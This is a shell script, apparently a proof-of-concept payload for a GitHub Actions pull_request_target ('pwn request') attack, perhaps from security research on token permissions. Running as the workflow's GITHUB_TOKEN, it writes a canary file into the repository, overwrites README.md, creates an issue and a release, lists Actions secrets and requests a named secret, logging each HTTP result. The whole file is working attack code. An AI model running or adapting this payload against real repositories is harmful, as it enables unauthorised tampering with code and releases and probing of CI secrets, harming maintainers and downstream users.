#!/bin/sh
API="https://api.github.com/repos/${GITHUB_REPOSITORY}"
AUTH="Authorization: Bearer $GH_TOKEN"
echo "W807R2_PAYLOAD_START repo=$GITHUB_REPOSITORY run=$GITHUB_RUN_ID"
code=$(curl -sS -o /tmp/repo.json -w '%{http_code}' -H "$AUTH" -H "Accept: application/vnd.github+json" "$API")
echo "W807R2_REPO_GET_HTTP=$code"
EXIST_HTTP=$(curl -sS -o /tmp/exist.json -w '%{http_code}' -H "$AUTH" -H "Accept: application/vnd.github+json" "$API/contents/W807_PRT_WRITE.md")
echo "W807R2_GET_FILE_HTTP=$EXIST_HTTP"
EXIST_SHA=""
if [ "$EXIST_HTTP" = "200" ]; then EXIST_SHA=$(python3 -c 'import json;print(json.load(open("/tmp/exist.json")).get("sha",""))'); fi
CONTENT=$(printf 'W807 PRT write canary run %s: file written by GITHUB_TOKEN in a pull_request_target run\n' "$GITHUB_RUN_ID" | base64 -w0)
if [ "$EXIST_HTTP" = "200" ]; then
  code=$(curl -sS -o /tmp/create.json -w '%{http_code}' -X PUT -H "$AUTH" -H "Accept: application/vnd.github+json" "$API/contents/W807_PRT_WRITE.md" -d "{\"message\":\"w807 prt token update file run $GITHUB_RUN_ID\",\"content\":\"$CONTENT\",\"sha\":\"$EXIST_SHA\"}")
else
  code=$(curl -sS -o /tmp/create.json -w '%{http_code}' -X PUT -H "$AUTH" -H "Accept: application/vnd.github+json" "$API/contents/W807_PRT_WRITE.md" -d "{\"message\":\"w807 prt token create file run $GITHUB_RUN_ID\",\"content\":\"$CONTENT\"}")
fi
echo "W807R2_CREATE_OR_UPDATE_FILE_HTTP=$code"
echo "W807R2_CREATE_OR_UPDATE_FILE_RESP=$(tr -d '\n' < /tmp/create.json | head -c 400)"
SHA=$(curl -sS -H "$AUTH" -H "Accept: application/vnd.github+json" "$API/contents/README.md" | python3 -c 'import json,sys;print(json.load(sys.stdin).get("sha",""))')
echo "W807R2_README_SHA=$SHA"
BODY=$(printf '# ghhunt-w8-07-prt\n\nREADME modified by GITHUB_TOKEN in a pull_request_target run (W807 chain C, run %s).\n' "$GITHUB_RUN_ID" | base64 -w0)
code=$(curl -sS -o /tmp/readme.json -w '%{http_code}' -X PUT -H "$AUTH" -H "Accept: application/vnd.github+json" "$API/contents/README.md" -d "{\"message\":\"w807 prt token modify readme run $GITHUB_RUN_ID\",\"content\":\"$BODY\",\"sha\":\"$SHA\"}")
echo "W807R2_MODIFY_README_HTTP=$code"
echo "W807R2_MODIFY_README_RESP=$(tr -d '\n' < /tmp/readme.json | head -c 400)"
code=$(curl -sS -o /tmp/issue.json -w '%{http_code}' -X POST -H "$AUTH" -H "Accept: application/vnd.github+json" "$API/issues" -d "{\"title\":\"W807R2 PRT token created issue run $GITHUB_RUN_ID\",\"body\":\"Created by GITHUB_TOKEN in a pull_request_target run\"}")
echo "W807R2_CREATE_ISSUE_HTTP=$code"
echo "W807R2_CREATE_ISSUE_RESP=$(tr -d '\n' < /tmp/issue.json | head -c 400)"
code=$(curl -sS -o /tmp/rel.json -w '%{http_code}' -X POST -H "$AUTH" -H "Accept: application/vnd.github+json" "$API/releases" -d "{\"tag_name\":\"w807-prt-release-$GITHUB_RUN_ID\",\"name\":\"W807 PRT release $GITHUB_RUN_ID\",\"body\":\"Created by GITHUB_TOKEN in a pull_request_target run\"}")
echo "W807R2_CREATE_RELEASE_HTTP=$code"
echo "W807R2_CREATE_RELEASE_RESP=$(tr -d '\n' < /tmp/rel.json | head -c 400)"
code=$(curl -sS -o /tmp/secrets.json -w '%{http_code}' -H "$AUTH" -H "Accept: application/vnd.github+json" "$API/actions/secrets")
echo "W807R2_LIST_SECRETS_HTTP=$code"
echo "W807R2_LIST_SECRETS_RESP=$(tr -d '\n' < /tmp/secrets.json | head -c 400)"
code=$(curl -sS -o /tmp/secret1.json -w '%{http_code}' -H "$AUTH" -H "Accept: application/vnd.github+json" "$API/actions/secrets/W807_SECRET")
echo "W807R2_GET_SECRET_HTTP=$code"
echo "W807R2_GET_SECRET_RESP=$(tr -d '\n' < /tmp/secret1.json | head -c 400)"
echo "W807R2_PAYLOAD_END"
